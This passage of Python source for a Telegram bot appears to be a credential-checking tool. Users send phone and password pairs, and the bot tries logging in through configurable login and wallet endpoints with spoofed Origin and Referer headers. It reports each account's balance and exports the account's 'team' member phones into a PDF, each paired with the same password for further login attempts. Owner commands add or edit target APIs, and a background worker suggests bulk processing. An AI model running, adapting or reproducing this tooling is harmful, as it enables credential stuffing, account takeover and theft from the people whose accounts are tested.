        "✅ API Selected.\n\n"
        "Send: `phone password` -> Only Balance\n"
        "Send: `phone password team` -> Balance + Team PDF", 
        parse_mode="Markdown"
    )
    return WAIT_NUM_INPUT

async def handle_num_input(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    args = update.message.text.strip().split()
    if len(args) < 2: return await update.message.reply_text("❌ Invalid format. Send: `phone password [team]`", parse_mode="Markdown")
    
    phone, password = args[0], args[1]
    do_team = False
    if len(args) >= 3 and args[2].lower() == "team":
        do_team = True

    api_key = user_data_store.get(user_id, {}).get("num_api")
    all_apis = get_all_apis()
    apis = all_apis if api_key == "ALL" else {api_key: all_apis.get(api_key)}
        
    msg = await update.message.reply_text(f"⏳ Testing on {len(apis)} APIs...")
    results = []
    
    # 🚨 NAYA: Team members ko list me collect karne ke liye
    pdf_team_members = []
    
    timeout = aiohttp.ClientTimeout(total=30)
    async with aiohttp.ClientSession(timeout=timeout) as session:
        for k, v in apis.items():
            if not v: continue
            res = await check_and_extract(session, v, phone, password, do_team=do_team)
            if res:
                results.append(f"✅ {v['name']}: Bal = `{res['balance']}`")
                
                if do_team:
                    team_list = res.get("team", [])
                    if team_list:
                        results.append(f"👥 {v['name']} Team: {len(team_list)} members (See PDF)")
                        # Collect for PDF
                        for member_phone in team_list:
                            pdf_team_members.append({
                                "phone": member_phone,
                                "password": password, # Same password
                                "extracted_from": phone
                            })
                    else:
                        results.append(f"👥 {v['name']} Team: No members")
            else:
                results.append(f"❌ {v['name']}: Login Fail")
            await asyncio.sleep(1.5)
            
    final_text = f"📱 *{phone}* Results:\n\n" + "\n".join(results)
    
    try: await msg.delete()
    except: pass
    
    await update.message.reply_text(final_text, parse_mode="Markdown")
    
    # 🚨 NAYA: Generate aur Send PDF
    if do_team and pdf_team_members:
        pdf_bytes, filename = generate_pdf(pdf_team_members, f"Team_{phone}", is_team=True)
        if pdf_bytes:
            await update.message.reply_document(
                document=io.BytesIO(pdf_bytes), 
                filename=filename, 
                caption=f"👥 Team PDF for `{phone}`\n🔢 Total: {len(pdf_team_members)}"
            )
        
    return ConversationHandler.END

# ==================== API MANAGEMENT COMMANDS ====================
async def api_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != OWNER_ID: return
    
    user_data_store.pop(OWNER_ID, None) 

    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton("➕ Add API", callback_data="api_add"), InlineKeyboardButton("📝 Edit API", callback_data="api_edit_list")],
        [InlineKeyboardButton("🗑️ Remove API", callback_data="api_remove_list")]
    ])
    await update.message.reply_text("⚙️ *API Control Center*\n\nChoose an option below:", reply_markup=kb, parse_mode="Markdown")
    return API_MENU

async def api_menu_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    
    try:
        if query.data == "api_add":
            await query.edit_message_text("Send format:\n`Name|Login_URL|Wallet_URL|Origin|Referer`", parse_mode="Markdown")
            return API_ADD
            
        elif query.data == "api_edit_list":
            apis = get_all_apis()
            kb = [[InlineKeyboardButton(v["name"], callback_data=f"api_edit_{k}") for k, v in apis.items()][i:i+2] for i in range(0, len(apis), 2)]
            kb.append([InlineKeyboardButton("🔙 Cancel", callback_data="api_cancel")])
            await query.edit_message_text("Select API to Edit:", reply_markup=InlineKeyboardMarkup(kb))
            return API_EDIT_SELECT
            
        elif query.data == "api_remove_list":
            apis = get_all_apis()
            kb = [[InlineKeyboardButton(f"❌ {v['name']}", callback_data=f"api_del_{k}") for k, v in apis.items()][i:i+2] for i in range(0, len(apis), 2)]
            kb.append([InlineKeyboardButton("🔙 Cancel", callback_data="api_cancel")])
            await query.edit_message_text("Select API to Remove:", reply_markup=InlineKeyboardMarkup(kb))
            return API_REMOVE_SELECT
            
    except BadRequest:
        pass
        
    return API_MENU

async def api_cancel(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    await query.edit_message_text("❌ Action Cancelled. Use /start or /api to continue.")
    return ConversationHandler.END

async def api_add_input(update: Update, context: ContextTypes.DEFAULT_TYPE):
    parts = update.message.text.strip().split("|")
    if len(parts) < 5: 
        await update.message.reply_text("❌ Invalid format. Use /cancel to exit.")
        return API_ADD
        
    name, login, wallet, origin, referer = [p.strip() for p in parts[:5]]
    key = name.lower().replace(" ", "_")
    
    custom = load_custom_apis()
    custom[key] = {"name": name, "login_url": login, "wallet_url": wallet, "origin": origin, "referer": referer}
    
    if save_custom_apis(custom):
        await update.message.reply_text(f"✅ API *{name}* Added Successfully!", parse_mode="Markdown")
    else:
        await update.message.reply_text(f"❌ Failed to save API to file. Check VPS permissions.")
        
    return ConversationHandler.END

async def api_edit_select(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    
    if query.data == "api_cancel": return await api_cancel(update, context)
        
    key = query.data.replace("api_edit_", "")
    user_data_store[query.from_user.id] = {"edit_api_key": key}
    api = get_all_apis().get(key, {})
    
    await query.edit_message_text(f"Current details:\n`{api.get('name')}|{api.get('login_url')}|{api.get('wallet_url')}|{api.get('origin')}|{api.get('referer')}`\n\nSend new details in same format:", parse_mode="Markdown")
    return API_EDIT_DATA

async def api_edit_input(update: Update, context: ContextTypes.DEFAULT_TYPE):
    parts = update.message.text.strip().split("|")
    if len(parts) < 5: 
        await update.message.reply_text("❌ Invalid format. Use /cancel to exit.")
        return API_EDIT_DATA
        
    old_key = user_data_store.get(update.effective_user.id, {}).get("edit_api_key")
    if not old_key: 
        await update.message.reply_text("❌ Session expired. Use /api again.")
        return ConversationHandler.END

    name, login, wallet, origin, referer = [p.strip() for p in parts[:5]]
    new_key = name.lower().replace(" ", "_")
    
    custom = load_custom_apis()
    if old_key in custom: del custom[old_key]
    if old_key in DEFAULT_APIS and new_key != old_key: custom[old_key] = {"deleted": True}
    
    custom[new_key] = {"name": name, "login_url": login, "wallet_url": wallet, "origin": origin, "referer": referer}
    
    if save_custom_apis(custom):
        await update.message.reply_text(f"✅ API *{name}* Updated Successfully!", parse_mode="Markdown")
    else:
        await update.message.reply_text(f"❌ Failed to save API to file.")
        
    return ConversationHandler.END

async def api_remove_select(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    
    if query.data == "api_cancel": return await api_cancel(update, context)

    key = query.data.replace("api_del_", "")
    custom = load_custom_apis()
    
    if key in DEFAULT_APIS: custom[key] = {"deleted": True}
    elif key in custom: del custom[key]
    
    if save_custom_apis(custom):
        await query.edit_message_text("🗑️ API removed successfully!")
    else:
        await query.edit_message_text("❌ Failed to remove API from file.")
        
    return ConversationHandler.END

# ==================== MAIN ====================
def main():
    init_db()
    
    async def bg_worker(app_instance):
        await asyncio.sleep(2)
        while True:
            try: await queue_worker(app_instance)
            except: pass
            await asyncio.sleep(2)

    async def post_init(application):
        application.create_task(bg_worker(application))

    app = Application.builder().token(BOT_TOKEN).post_init(post_init).build()
    
    main_conv = ConversationHandler(
        entry_points=[CommandHandler("start", start_cmd)],
        states={
            WAIT_API_SELECT: [
                CallbackQueryHandler(toggle_api, pattern="^toggle_"), 
                CallbackQueryHandler(select_all_apis, pattern="^select_all$"), 
                CallbackQueryHandler(confirm_apis, pattern="^confirm_api$")
            ],
            WAIT_PDF: [
                MessageHandler(filters.Document.PDF, handle_pdf),
                CallbackQueryHandler(change_apis_callback, pattern="^change_apis$")
            ]
        },
        fallbacks=[
            CommandHandler("start", start_cmd), 
            CommandHandler("stop", stop_cmd), 
            CommandHandler("api", api_cmd), 
            CommandHandler("cancel", cancel_cmd)
        ]
    )
    
    api_conv = ConversationHandler(
        entry_points=[CommandHandler("api", api_cmd)],
        states={
            API_MENU: [CallbackQueryHandler(api_menu_callback, pattern="^api_(add|edit_list|remove_list)$")],
            API_ADD: [MessageHandler(filters.TEXT & ~filters.COMMAND, api_add_input)],
            API_EDIT_SELECT: [CallbackQueryHandler(api_edit_select, pattern="^api_(edit_|cancel)")],
            API_EDIT_DATA: [MessageHandler(filters.TEXT & ~filters.COMMAND, api_edit_input)],
            API_REMOVE_SELECT: [CallbackQueryHandler(api_remove_select, pattern="^api_(del_|cancel)")]
        },
        fallbacks=[
            CommandHandler("start", start_cmd), 
            CommandHandler("stop", stop_cmd),
            CommandHandler("cancel", api_cancel),
            CommandHandler("api", api_cmd)
        ],
        allow_reentry=True 
    )

    number_conv = ConversationHandler(
        entry_points=[CommandHandler("Number", number_cmd)],
        states={
            WAIT_NUM_API: [CallbackQueryHandler(handle_num_api, pattern="^numapi_")],
            WAIT_NUM_INPUT: [MessageHandler(filters.TEXT & ~filters.COMMAND, handle_num_input)]
        },
        fallbacks=[CommandHandler("start", start_cmd), CommandHandler("stop", stop_cmd)]
    )

    app.add_handler(main_conv)
    app.add_handler(api_conv)
    app.add_handler(number_conv)
    
    app.add_handler(MessageHandler(filters.Document.PDF, handle_pdf))
    
    app.add_handler(CommandHandler("pending", pending_cmd))
    app.add_handler(CallbackQueryHandler(delete_pending_callback, pattern="^del_pending_"))
    
    app.add_handler(CommandHandler("team", team_cmd))
    app.add_handler(CommandHandler("newpdf", newpdf_cmd))
    app.add_handler(CommandHandler("check", check_cmd))
    app.add_handler(CommandHandler("stop", stop_cmd))
    app.add_handler(CommandHandler("resume", resume_cmd))

    print("✅ Bot Started! Commands: /start /api /Number /pending /team /newpdf /check /stop /resume /cancel")
    app.run_polling(allowed_updates=Update.ALL_TYPES, drop_pending_updates=True)

if __name__ == "__main__":
    main()
